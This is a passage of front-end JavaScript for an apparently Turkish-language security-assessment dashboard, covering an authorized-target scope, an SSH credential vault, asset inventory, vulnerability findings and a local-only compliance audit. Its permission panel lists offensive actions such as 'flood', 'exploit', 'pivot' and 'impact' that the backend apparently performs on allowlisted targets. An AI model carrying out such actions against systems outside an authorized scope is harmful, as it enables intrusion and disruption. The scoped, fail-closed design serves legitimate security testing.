    api('/api/authz/scope'), api('/api/credentialed/profiles'), api('/api/authz/audit')
  ]);
  if(scope) {
    renderJson('authz-scope-status',scope);
    const tb=$('authz-targets-tbody');
    if(tb) {
      const rows=(scope.targets||[]).map(t=>
        `<tr><td>${esc(t)}</td><td><button class="btn br" onclick="window.authzRemoveTarget(decodeURIComponent('${encodeURIComponent(t)}'))">Sil</button></td></tr>`
      );
      tb.innerHTML=rows.length?rows.join(''):'<tr><td colspan="2" class="dim" style="text-align:center;padding:16px">Hedef yok — fail-closed</td></tr>';
    }
    const box=$('authz-actions');
    if(box) {
      const allowed=scope.allowed_actions||[];
      const valid=scope.valid_actions||['scan','vuln','compliance','credentialed','flood','exploit','pivot','impact'];
      box.innerHTML=valid.map(a=>
        `<label style="font-size:11px"><input type="checkbox" class="authz-action" value="${esc(a)}" ${allowed.includes(a)?'checked':''}> ${esc(a)}</label>`
      ).join('');
    }
  }
  if(profiles) {
    window.__authzProfiles = profiles.profiles||[];
    renderAuthzProfiles(profiles.profiles||[]);
    const sel=$('authz-run-profile');
    if(sel) {
      const prev=sel.value;
      sel.innerHTML='<option value="auto">auto (ilk profil)</option>'+
        (profiles.profiles||[]).map(p=>`<option value="${esc(p.name)}">${esc(p.name)} (${esc(p.platform)})</option>`).join('');
      if([...sel.options].some(o=>o.value===prev)) sel.value=prev;
    }
  }
  if(audit) renderJson('authz-audit',audit.entries||[]);
};

function renderAuthzProfiles(list) {
  const tb=$('authz-profiles-tbody'); if(!tb) return;
  const rows=list.map(p=>{
    const cred=[p.has_password?'şifre':'',p.has_key?'anahtar':''].filter(Boolean).join('+')||'YOK';
    return `<tr><td>${esc(p.name)}</td><td>${esc(p.platform)}</td><td>${esc(p.username||'--')}</td><td>${p.port}</td><td>${esc(cred)}</td>`+
      `<td><button class="btn br" onclick="window.authzDeleteProfile(decodeURIComponent('${encodeURIComponent(p.name)}'))">Sil</button></td></tr>`;
  });
  tb.innerHTML=rows.length?rows.join(''):'<tr><td colspan="6" class="dim" style="text-align:center;padding:16px">Profil yok</td></tr>';
}

window.authzAddTarget = async function() {
  const el=$('authz-new-target'); const t=(el?.value||'').trim();
  if(!t){clog('authz','Hedef girin','warn');return;}
  const r=await api('/api/authz/target',{method:'POST',body:{target:t}});
  if(r?.ok){ if(el) el.value=''; clog('authz',`Yetkili hedef eklendi: ${t}`,'ok'); }
  else clog('authz','Hedef eklenemedi: '+(r?.reason||'unknown'),'err');
  window.loadAuthz?.();
};
window.authzRemoveTarget = async function(t) {
  if(!confirm(`"${t}" yetkili hedeflerden çıkarılsın mı?`)) return;
  const r=await api('/api/authz/target',{method:'DELETE',body:{target:t}});
  clog('authz',r?.ok?`Hedef çıkarıldı: ${t}`:'Hedef çıkarılamadı',r?.ok?'ok':'err');
  window.loadAuthz?.();
};
window.authzSaveActions = async function() {
  const actions=[...document.querySelectorAll('.authz-action:checked')].map(x=>x.value);
  const r=await api('/api/authz/actions',{method:'POST',body:{actions}});
  clog('authz',r?.ok?`İzinli eylemler kaydedildi: ${actions.join(', ')}`:'Eylemler kaydedilemedi',r?.ok?'ok':'err');
  window.loadAuthz?.();
};
window.authzSaveProfile = async function() {
  const body={
    name:($('authz-profile-name')?.value||'').trim(),
    platform:$('authz-profile-platform')?.value||'linux',
    username:($('authz-profile-username')?.value||'').trim(),
    password:$('authz-profile-password')?.value||'',
    key_path:($('authz-profile-key')?.value||'').trim(),
    port:parseInt($('authz-profile-port')?.value||'22',10),
    timeout:parseInt($('authz-profile-timeout')?.value||'15',10),
    host_key_verify:$('authz-profile-verify')?.checked!==false
  };
  const r=await api('/api/credentialed/profile',{method:'POST',body});
  if(r?.ok){
    $('authz-profile-password').value='';
    clog('authz',`Profil kaydedildi: ${body.name} (şifre/anahtar API'ye dönmedi)`,'ok');
  } else clog('authz','Profil kaydedilemedi: '+(r?.reason||'unknown'),'err');
  window.loadAuthz?.();
};
window.authzDeleteProfile = async function(n) {
  if(!confirm(`"${n}" profili silinsin mi?`)) return;
  const r=await api('/api/credentialed/profile',{method:'DELETE',body:{name:n}});
  clog('authz',r?.ok?`Profil silindi: ${n}`:'Profil silinemedi',r?.ok?'ok':'err');
  window.loadAuthz?.();
};

function authzIdle(){
  currentAuthzTask=null;
  if(authzPollTimer){clearInterval(authzPollTimer);authzPollTimer=null;}
  const b=$('authz-run-btn'); if(b){b.disabled=false;b.textContent='▶ Canlı SSH Envanter Testi';}
  const s=$('authz-stop-btn'); if(s) s.disabled=true;
}
window.authzStopSsh = async function(){
  if(!currentAuthzTask) return;
  await api('/api/nessus/cancel/'+encodeURIComponent(currentAuthzTask),{method:'POST',body:{}});
  clog('authz','SSH testi iptal edildi','warn');
};
window.authzRunSsh = async function(){
  const target=($('authz-run-target')?.value||'').trim();
  if(!target){clog('authz','Yetkili hedef girin','warn');return;}
  if(!(window.__authzProfiles||[]).length){
    setText('authz-run-stage','error · kimlik bilgisi profili yok');
    renderJson('authz-run-results',{
      error:'credential_vault_empty',
      note:'Önce Kimlik Bilgisi Profilleri panelinden bir profil oluşturun; şifre/anahtar yalnızca yerel kasaya yazılır.',
      simulated:false
    });
    clog('authz','Kasada profil yok; önce profil oluşturun','err');
    return;
  }
  const profile=$('authz-run-profile')?.value||'auto';
  const timeout=parseInt($('authz-run-timeout')?.value||'180',10);
  const r=await api('/api/credentialed/run',{method:'POST',body:{target,profile,timeout}});
  if(!r?.task_id){
    renderJson('authz-run-results',r);
    clog('authz','SSH testi başlatılamadı: '+(r?.error||'unknown'),'err');
    return;
  }
  currentAuthzTask=r.task_id;
  const b=$('authz-run-btn'); if(b){b.disabled=true;b.textContent='▶ Çalışıyor...';}
  const s=$('authz-stop-btn'); if(s) s.disabled=false;
  setText('authz-run-stage','queued');
  setText('authz-run-results',`Başlatıldı: ${r.task_id}`);
  if(authzPollTimer) clearInterval(authzPollTimer);
  authzPollTimer=setInterval(()=>window.authzPollResult(),600);
};
window.authzPollResult = async function(){
  if(!currentAuthzTask) return;
  const res=await api('/api/nessus/results/'+encodeURIComponent(currentAuthzTask));
  if(!res) return;
  const st=res.status||'';
  const steps=Array.isArray(res.steps)?res.steps:[];
  const last=steps.length?steps[steps.length-1]:null;
  setText('authz-run-stage',st+(last?` · ${last.stage}: ${last.status} — ${last.detail||''}`:''));
  const pct=st==='completed'?100:st==='error'?0:Math.min(95,steps.length*20);
  const bar=$('authz-run-progress'); if(bar) bar.style.width=pct+'%';
  renderJson('authz-run-results',res);
  if(['completed','error','cancelled'].includes(st)){
    if(authzPollTimer){clearInterval(authzPollTimer);authzPollTimer=null;}
    authzIdle();
    clog('authz',`SSH testi ${st}`,st==='error'?'err':st==='cancelled'?'warn':'ok');
  }
};

const authzTab=document.querySelector('[data-tab="authz"]');
if(authzTab) authzTab.addEventListener('click',()=>window.loadAuthz?.());

// ── ASSETS / ASSET INVENTORY (GERÇEK GÖZLEMLER) ──────────────────────────────
let currentAssetsTask=null;

window.loadAssets = async function() {
  const [status, snap] = await Promise.all([
    api('/api/assets/status'), api('/api/assets')
  ]);
  if(status) renderJson('assets-status',status);
  if(snap) renderAssetsSnapshot(snap);
};

function renderAssetsSnapshot(snap) {
  if(!snap) return;
  renderJson('assets-results',snap);
  const c=snap.counts||{};
  setText('assets-summary',`varlık=${snap.total||0} | MAC=${c.with_mac||0} | hostname=${c.with_hostname||0} | OS=${c.with_os||0} | açık port=${c.total_open_ports||0}`);
  setText('assets-count',String(snap.total||0));
  const tb=$('assets-tbody');
  if(!tb) return;
  const rows=(snap.assets||[]).map(a=>{
    const ports=(a.open_ports||[]).map(p=>`${p.port}${p.service?'('+esc(p.service)+')':''}`).join(', ')||'--';
    const os=a.os?.name||'--';
    const src=(a.sources||[]).join(', ')||'--';
    const mac=a.mac||'--';
    const vendor=a.vendor||'--';
    const host=a.hostname||'--';
    return `<tr><td>${esc(a.ip)}</td><td>${esc(mac)}</td><td>${esc(vendor)}</td><td>${esc(host)}</td><td>${esc(os)}</td><td>${esc(ports)}</td><td>${esc(src)}</td></tr>`;
  });
  tb.innerHTML=rows.length?rows.join(''):'<tr><td colspan="7" class="dim" style="text-align:center;padding:30px">Gözlemlenmiş varlık yok</td></tr>';
}

window.refreshAssets = async function() {
  if(currentAssetsTask) { clog('assets','Aktif envanter yenileme var','warn'); return; }
  btn('assets-refresh-btn',true); stopBtn('assets-stop-btn',false);
  setText('assets-stage','queued'); setProgress('assets-progress',5);
  setText('assets-steps','--');
  const d=await api('/api/assets/refresh',{method:'POST'});
  if(!d?.task_id) {
    btn('assets-refresh-btn',false); stopBtn('assets-stop-btn',true);
    setText('assets-stage','error');
    renderJson('assets-results',d||{error:'api_unavailable'});
    return;
  }
  currentAssetsTask=d.task_id;
  activeTasks[d.task_id]={tool:'assets',target:'local_network'}; refreshTaskCount();
  clog('assets','Gerçek ağ keşfi/envanter yenilemesi başladı','info');
  pollAssets(d.task_id);
};

function pollAssets(id) {
  const iv=setInterval(async()=>{
    const d=await api('/api/assets/status/'+encodeURIComponent(id));
    if(!d) return;
    if((d.steps||[]).length) {
      setText('assets-steps',d.steps.map(s=>`${s.stage||''} ${s.status||''} ${s.detail||''}`).join('\n'));
    }
    if(d.status==='running') {
      const last=(d.steps||[]).slice(-1)[0];
      if(last) setText('assets-stage',last.stage+': '+last.status);
      return;
    }
    clearInterval(iv);
    renderJson('assets-results',d);
    if(d.snapshot) renderAssetsSnapshot(d.snapshot);
    assetsIdle();
  },1000);
}

function assetsIdle() {
  currentAssetsTask=null;
  btn('assets-refresh-btn',false); stopBtn('assets-stop-btn',true);
}

window.stopAssets = async function() {
  if(!currentAssetsTask) { clog('assets','Aktif envanter işi yok','warn'); return; }
  await api('/api/assets/cancel/'+encodeURIComponent(currentAssetsTask),{method:'POST'});
  clog('assets','Envanter yenileme iptali istendi','warn');
};

function handleAssetsProgress(d) {
  if(!d || d.task_id!==currentAssetsTask) return;
  if(d.progress!=null) setProgress('assets-progress',d.progress);
  if(d.stage) setText('assets-stage',d.stage);
}
function handleAssetsComplete(d) {
  if(!d || d.task_id!==currentAssetsTask) return;
  setProgress('assets-progress',100);
  renderJson('assets-results',d);
  if(d.snapshot) renderAssetsSnapshot(d.snapshot);
  clog('assets',`Envanter tamamlandı — ${d.assets_total||0} varlık`,'ok');
  assetsIdle();
}
function handleAssetsCancelled(d) {
  if(!d || d.task_id!==currentAssetsTask) return;
  setText('assets-stage','cancelled');
  clog('assets','Envanter yenileme iptal edildi','warn');
  assetsIdle();
}
function handleAssetsError(d) {
  if(!d || d.task_id!==currentAssetsTask) return;
  setText('assets-stage','error');
  renderJson('assets-results',d);
  clog('assets',`Envanter hatası: ${d.error||'unknown'}`,'err');
  assetsIdle();
}

const assetsTab=document.querySelector('[data-tab="assets"]');
if(assetsTab) assetsTab.addEventListener('click',()=>window.loadAssets?.());

// ── FINDINGS / VULNERABILITIES (GERÇEK MOTOR ÇIKTILARI) ───────────────────────
let currentFindingsSnapshot=null;

function findingSeverityTag(sev) {
  const s=String(sev||'info').toLowerCase();
  const cls = (s==='critical'||s==='high') ? 'tdanger' : (s==='medium' ? 'twarn' : (s==='low' ? 'tlan' : 'tgw'));
  return `<span class="tag ${cls}">${esc(s)}</span>`;
}

window.loadFindings = async function() {
  const [status, snap] = await Promise.all([
    api('/api/findings/status'), api('/api/findings')
  ]);
  if(status) renderJson('findings-status',status);
  if(snap) {
    currentFindingsSnapshot=snap;
    renderJson('findings-raw',snap);
    setText('findings-results',snap.note||'Yalnızca gerçek motor çıktıları gösterilir.');
    const c=snap.counts||{};
    setText('findings-summary',`toplam=${snap.total||0} | critical=${c.critical||0} | high=${c.high||0} | medium=${c.medium||0} | low=${c.low||0} | info=${c.info||0} | verified=${c.verified||0} | CVE=${c.cve_linked||0}`);
    const sel=$('findings-source');
    if(sel) {
      const prev=sel.value;
      const srcs=Object.keys(snap.by_source||{}).sort();
      sel.innerHTML='<option value="">Tümü</option>'+srcs.map(s=>`<option value="${esc(s)}">${esc(s)}</option>`).join('');
      sel.value=srcs.includes(prev)?prev:'';
    }
    window.renderFindingsTable();
  }
};

window.renderFindingsTable = function() {
  const snap=currentFindingsSnapshot;
  const tb=$('findings-tbody');
  if(!snap || !tb) return;
  const sevFilter=($('findings-severity')||{}).value||'';
  const srcFilter=($('findings-source')||{}).value||'';
  const rows=(snap.findings||[]).filter(f=>{
    if(sevFilter && f.severity!==sevFilter) return false;
    if(srcFilter && !(f.sources||[]).includes(srcFilter)) return false;
    return true;
  });
  setText('findings-count',String(rows.length));
  const html=rows.map(f=>{
    const port=f.port ? String(f.port) : '--';
    const svc=f.service ? ` (${esc(f.service)})` : '';
    const cve=f.cve ? esc(f.cve) : '--';
    const src=(f.sources||[]).join(', ')||'--';
    const verify=f.verified ? '<span class="tag tlan">verified</span>' : '<span class="tag tgw">unverified</span>';
    const title=`<span title="${esc(f.verification||'kaynak doğrulama bildirmedi')}">${esc(f.title)}</span>`;
    return `<tr><td>${findingSeverityTag(f.severity)}</td><td>${title}</td><td>${esc(f.target)}</td><td>${esc(port+svc)}</td><td>${cve}</td><td>${esc(src)}</td><td>${verify}</td></tr>`;
  });
  tb.innerHTML=html.length?html.join(''):'<tr><td colspan="7" class="dim" style="text-align:center;padding:30px">Filtreye uyan gerçek bulgu yok</td></tr>';
};

window.refreshFindings = async function() {
  btn('findings-refresh-btn',true);
  try {
    await window.loadFindings();
    clog('findings',`Bulgular yeniden yüklendi — ${currentFindingsSnapshot?.total||0} kayıt`,'ok');
  } catch(e) {
    clog('findings',`Yükleme hatası: ${e?.message||e}`,'err');
  } finally {
    btn('findings-refresh-btn',false);
  }
};

const findingsTab=document.querySelector('[data-tab="findings"]');
if(findingsTab) findingsTab.addEventListener('click',()=>window.loadFindings?.());

// ── COMPLIANCE / PATCH AUDIT (YEREL, SALT-OKUNUR) ─────────────────────────────
let currentComplianceTask=null;
let currentComplianceData=null;
let complianceStatusData=null;

function isLocalComplianceTarget(value) {
  const v=String(value||'').trim().toLowerCase();
  if(v==='localhost'||v==='::1') return true;
  const m=v.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/);
  if(!m) return false;
  const o=m.slice(1).map(Number);
  if(o.some(x=>x>255)) return false;
  if(o[0]===127) return true;
  if(o[0]===10) return true;
  if(o[0]===172 && o[1]>=16 && o[1]<=31) return true;
  if(o[0]===192 && o[1]===168) return true;
  if(o[0]===169 && o[1]===254) return true;
  return false;
}

function ensureLocalComplianceTarget() {
  const input=$('compliance-target');
  if(!input) return;
  if(!isLocalComplianceTarget(input.value)) {
    input.value='127.0.0.1';
    clog('compliance','Uzak hedef yerel denetim için kullanılamaz; hedef 127.0.0.1 yapıldı','warn');
  }
}

window.loadComplianceStatus = async function() {
  ensureLocalComplianceTarget();
  const d=await api('/api/compliance/status');
  if(!d) return;
  complianceStatusData=d;
  renderJson('compliance-status',d);
  const sel=$('compliance-profile');
  if(sel) {
    const prev=sel.value||'auto';
    const profiles=d.profiles||[];
    sel.innerHTML=profiles.map(p=>`<option value="${esc(p.id)}">${esc(p.id)} — ${esc(p.description)}</option>`).join('');
    sel.value=profiles.some(p=>p.id===prev)?prev:'auto';
  }
  window.updateComplianceInfo?.();
};

window.updateComplianceInfo = function() {
  const sel=$('compliance-profile'); const info=$('compliance-info');
  if(!sel||!info) return;
  const p=(complianceStatusData?.profiles||[]).find(x=>x.id===sel.value);
  setText('compliance-info',p?`${p.id}: ${p.description}`:'--');
};

function complianceStatusTag(s) {
  const v=String(s||'unknown');
  const cls=(v==='pass')?'tlan':(v==='fail')?'tdanger':(v==='unknown')?'twarn':'tgw';
  const label=(v==='not_applicable')?'n/a':v;
  return `<span class="tag ${cls}">${esc(label)}</span>`;
}

window.renderComplianceTable = function() {
  const tb=$('compliance-tbody');
  if(!tb) return;
  const filter=($('compliance-filter')||{}).value||'';
  const rows=(currentComplianceData?.checks||[]).filter(c=>!filter||c.status===filter);
  setText('compliance-count',String(rows.length));
  const html=rows.map(c=>{
    const detail=`<span title="${esc(c.detail||'')}">${esc(c.detail||'--')}</span>`;
    const ev=`<span title="${esc(c.command||'')}">${esc(c.evidence||'--')}</span>`;
    return `<tr><td>${esc(c.title)}<div class="dim">${esc(c.id)}</div></td><td>${complianceStatusTag(c.status)}</td><td>${esc(c.severity)}</td><td>${detail}</td><td>${ev}</td><td>${esc(c.source||'--')}</td></tr>`;
  });
  tb.innerHTML=html.length?html.join(''):'<tr><td colspan="6" class="dim" style="text-align:center;padding:30px">Filtreye uyan kontrol yok</td></tr>';
};

function renderComplianceResult(d) {
  if(!d) return;
  currentComplianceData=d;
  renderJson('compliance-results',d);
  const c=d.counts||{};
  setText('compliance-summary',`overall=${d.overall||'--'} | pass=${c.pass||0} | fail=${c.fail||0} | info=${c.info||0} | unknown=${c.unknown||0} | n/a=${c.not_applicable||0} | platform=${d.platform||'--'} | remote_credentialed=${d.remote_credentialed===true}`);
  window.renderComplianceTable();
}

window.startCompliance = async function() {
  if(currentComplianceTask) {
    const old=await api('/api/compliance/status/'+encodeURIComponent(currentComplianceTask));
    if(old && old.status && old.status!=='running') {
      complianceIdle();
    } else {
      setText('compliance-stage',`Aktif denetim var: ${currentComplianceTask}`);
      btn('compliance-start-btn',true); stopBtn('compliance-stop-btn',false);
      clog('compliance','Aktif denetim var; önce Stop veya tamamlanmasını bekleyin','warn');
      return;
    }
  }
  let target=(($('compliance-target')||{}).value||'127.0.0.1').trim();
  const profile=($('compliance-profile')||{}).value||'auto';
  if(!isLocalComplianceTarget(target)) {
    const original=target;
    target='127.0.0.1';
    const input=$('compliance-target'); if(input) input.value=target;
    clog('compliance',`Uzak hedef ${original} yerel denetimde kullanılamaz; 127.0.0.1 ile çalıştırılıyor`,'warn');
  }
  btn('compliance-start-btn',true); stopBtn('compliance-stop-btn',false);
  setText('compliance-stage','queued'); setProgress('compliance-progress',5);
  setText('compliance-steps','--');
  const d=await api('/api/compliance/scan',{method:'POST',body:{target,profile}});
  if(!d?.task_id) {
    btn('compliance-start-btn',false); stopBtn('compliance-stop-btn',true);
    setText('compliance-stage','error');
    renderJson('compliance-results',d||{error:'api_unavailable'});
    return;
  }
  currentComplianceTask=d.task_id;
  activeTasks[d.task_id]={tool:'compliance',target:target}; refreshTaskCount();
  clog('compliance',`Yerel denetim başladı — ${profile} / ${target}`,'info');
  pollCompliance(d.task_id);
};

function pollCompliance(id) {
  const iv=setInterval(async()=>{
    const d=await api('/api/compliance/status/'+encodeURIComponent(id));
    if(!d) return;
    if((d.steps||[]).length) {
      setText('compliance-steps',d.steps.map(s=>`${s.stage||''} ${s.progress||0}% ${s.detail||''}`).join('\n'));
    }
    if(d.status==='running') {
      const last=(d.steps||[]).slice(-1)[0];
      if(last) setText('compliance-stage',`${last.stage}: ${last.detail}`);
      return;
    }
    clearInterval(iv);
    if(currentComplianceTask!==id) return;
    renderComplianceResult(d);
    if(d.status==='completed') clog('compliance',`Denetim tamamlandı — ${d.overall||'--'}`,'ok');
    if(d.status==='cancelled') clog('compliance','Denetim iptal edildi','warn');
    if(d.status==='error') clog('compliance',`Denetim hatası: ${d.error||'unknown'}`,'err');
    complianceIdle();
  },1000);
}

function complianceIdle() {
  currentComplianceTask=null;
  btn('compliance-start-btn',false); stopBtn('compliance-stop-btn',true);
}

window.stopCompliance = async function() {
  if(!currentComplianceTask) { clog('compliance','Aktif denetim yok','warn'); return; }
  await api('/api/compliance/cancel/'+encodeURIComponent(currentComplianceTask),{method:'POST'});
  clog('compliance','Denetim iptali istendi','warn');
};

function handleComplianceProgress(d) {
  if(!d || d.task_id!==currentComplianceTask) return;
  if(d.progress!=null) setProgress('compliance-progress',d.progress);
  if(d.stage) setText('compliance-stage',d.stage);
}
function handleComplianceComplete(d) {
  if(!d || d.task_id!==currentComplianceTask) return;
  setProgress('compliance-progress',100);
  renderComplianceResult(d);
  clog('compliance',`Denetim tamamlandı — ${d.overall||'--'}`,'ok');
  complianceIdle();
}
function handleComplianceCancelled(d) {
  if(!d || d.task_id!==currentComplianceTask) return;
  setText('compliance-stage','cancelled');
  clog('compliance','Denetim iptali alındı','warn');
  if(d.checks) { renderComplianceResult(d); complianceIdle(); }
}
function handleComplianceError(d) {
  if(!d || d.task_id!==currentComplianceTask) return;
  setText('compliance-stage','error');
  renderComplianceResult(d);
  clog('compliance',`Denetim hatası: ${d.error||'unknown'}`,'err');
  complianceIdle();
}

const complianceTab=document.querySelector('[data-tab="compliance"]');
if(complianceTab) complianceTab.addEventListener('click',()=>window.loadComplianceStatus?.());
window.addEventListener('pageshow',()=>window.loadComplianceStatus?.());


// Cloud panelinde run butonu yoksa (eski cache'li ERB) çalışma zamanında enjekte et.
(function(){
  function ensureCloudRunButton(){
    const out=document.getElementById('cloud-result');
    if(!out) return;
    const field=out.parentElement;
    if(!field || field.querySelector('[data-cloud-run]')) return;
    const b=document.createElement('button');
    b.className='btn bo';
    b.setAttribute('data-cloud-run','1');
    b.style.marginBottom='8px';
    b.textContent='?? Tespit Et';
    b.onclick=async()=>{
      const o=document.getElementById('cloud-result');
      o.textContent='Gerçek metadata sondaları çalışıyor...';
      try{
        const r=await fetch('/api/cloud/discover').then(x=>x.json());
        o.textContent=JSON.stringify(r,null,2);
      }catch(e){
        o.textContent='API erişilemedi: '+e.message;
      }
    };
    field.insertBefore(b,out);
  }
  ensureCloudRunButton();
  window.addEventListener('pageshow',ensureCloudRunButton);
})();

// Analiz panelinde run butonu yoksa (eski cache'li ERB) calisma zamaninda enjekte et.
(function(){
  function ensureMlRunButton(){
    const out=document.getElementById('ml-result');
    if(!out) return;
    const field=out.parentElement;
    if(!field || field.querySelector('[data-ml-run]')) return;
    const b=document.createElement('button');
    b.className='btn bo';
    b.setAttribute('data-ml-run','1');
    b.style.marginBottom='8px';
    b.textContent='\u{1F4C8} Analiz Et';
    b.onclick=async()=>{
      const o=document.getElementById('ml-result');
      o.textContent='Gercek paketler analiz ediliyor...';
      try{
        const r=await fetch('/api/ml/detect',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}'}).then(x=>x.json());
        o.textContent=JSON.stringify(r,null,2);
      }catch(e){
        o.textContent='API erisilemedi: '+e.message;
      }
    };
    field.insertBefore(b,out);
  }
  ensureMlRunButton();
  window.addEventListener('pageshow',ensureMlRunButton);
})();

// DHCP panelinde run butonu yoksa (eski cache'li ERB) calisma zamaninda enjekte et.
(function(){
  function ensureDhcpRunButton(){
    const out=document.getElementById('dhcp-result');
    if(!out) return;
    const field=out.parentElement;
    if(!field || field.querySelector('[data-dhcp-run]')) return;
    const b=document.createElement('button');
    b.className='btn bo';
    b.setAttribute('data-dhcp-run','1');
    b.style.marginBottom='8px';
    b.textContent='\u{1F50C} Analiz Et';
    b.onclick=async()=>{
      const o=document.getElementById('dhcp-result');
      o.textContent='Gercek DHCP kaynaklari okunuyor...';
      try{
        const r=await fetch('/api/dhcp/analyze',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}'}).then(x=>x.json());
        o.textContent=JSON.stringify(r,null,2);
      }catch(e){
        o.textContent='API erisilemedi: '+e.message;
      }
    };
    field.insertBefore(b,out);
  }
  ensureDhcpRunButton();
  window.addEventListener('pageshow',ensureDhcpRunButton);
})();

// MITRE panelinde run butonu yoksa (eski cache'li ERB) calisma zamaninda enjekte et.
(function(){
  function ensureMitreRunButton(){
    const out=document.getElementById('mitre-result');
    if(!out) return;
    const field=out.parentElement;
    if(!field || field.querySelector('[data-mitre-run]')) return;
    const b=document.createElement('button');
    b.className='btn bo';
    b.setAttribute('data-mitre-run','1');
    b.style.marginBottom='8px';
    b.textContent='\u{1F3AF} Esle';
    b.onclick=async()=>{
      const o=document.getElementById('mitre-result');
      o.textContent='Gercek bulgular ATT&CK feed ile esleniyor...';
      try{
        const r=await fetch('/api/mitre/map',{method:'POST',headers:{'Content-Type':'application/json'},body:'{}'}).then(x=>x.json());
        o.textContent=JSON.stringify(r,null,2);
      }catch(e){
        o.textContent='API erisilemedi: '+e.message;
      }
    };
    field.insertBefore(b,out);
  }
  ensureMitreRunButton();
  window.addEventListener('pageshow',ensureMitreRunButton);
})();

// Risk / CVSS / Compliance / Remediation paneli: eski cache'li ERB'de run butonlari yoksa enjekte et.
(function(){
  function makeButton(outId, attr, label, url, body){
    const out=document.getElementById(outId);
    if(!out) return;
    const field=out.parentElement;
    if(!field || field.querySelector('['+attr+']')) return;
    const b=document.createElement('button');
    b.className='btn bo';
    b.setAttribute(attr,'1');
    b.style.marginBottom='8px';
    b.textContent=label;
    b.onclick=async()=>{
      const o=document.getElementById(outId);
      let payload=body;
      if(typeof body==='function') payload=body();
      o.textContent='Gercek bulgular isleniyor...';
      try{
        const r=await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(payload||{})}).then(x=>x.json());
        o.textContent=JSON.stringify(r,null,2);
      }catch(e){
        o.textContent='API erisilemedi: '+e.message;
      }
    };
    field.insertBefore(b,out);
  }
  function ensure(){
    makeButton('risk-result','data-risk-run','\u{1F6E1}\uFE0F Analiz Et','/api/risk/analyze',{});
    makeButton('remediation-result','data-remediation-run','\u270F\uFE0E Durum Guncelle','/api/remediation/update',function(){
      const id=(document.getElementById('rem-id')||{}).value||'';
      if(!id.trim()){document.getElementById('remediation-result').textContent='Bulgu ID gerekli.';return null;}
      return {
        id:id.trim(),
        status:(document.getElementById('rem-status')||{}).value||'open',
        note:((document.getElementById('rem-note')||{}).value||'').trim(),
        operator:((document.getElementById('rem-operator')||{}).value||'').trim()
      };
    });
  }
  ensure();
  window.addEventListener('pageshow',ensure);
})();
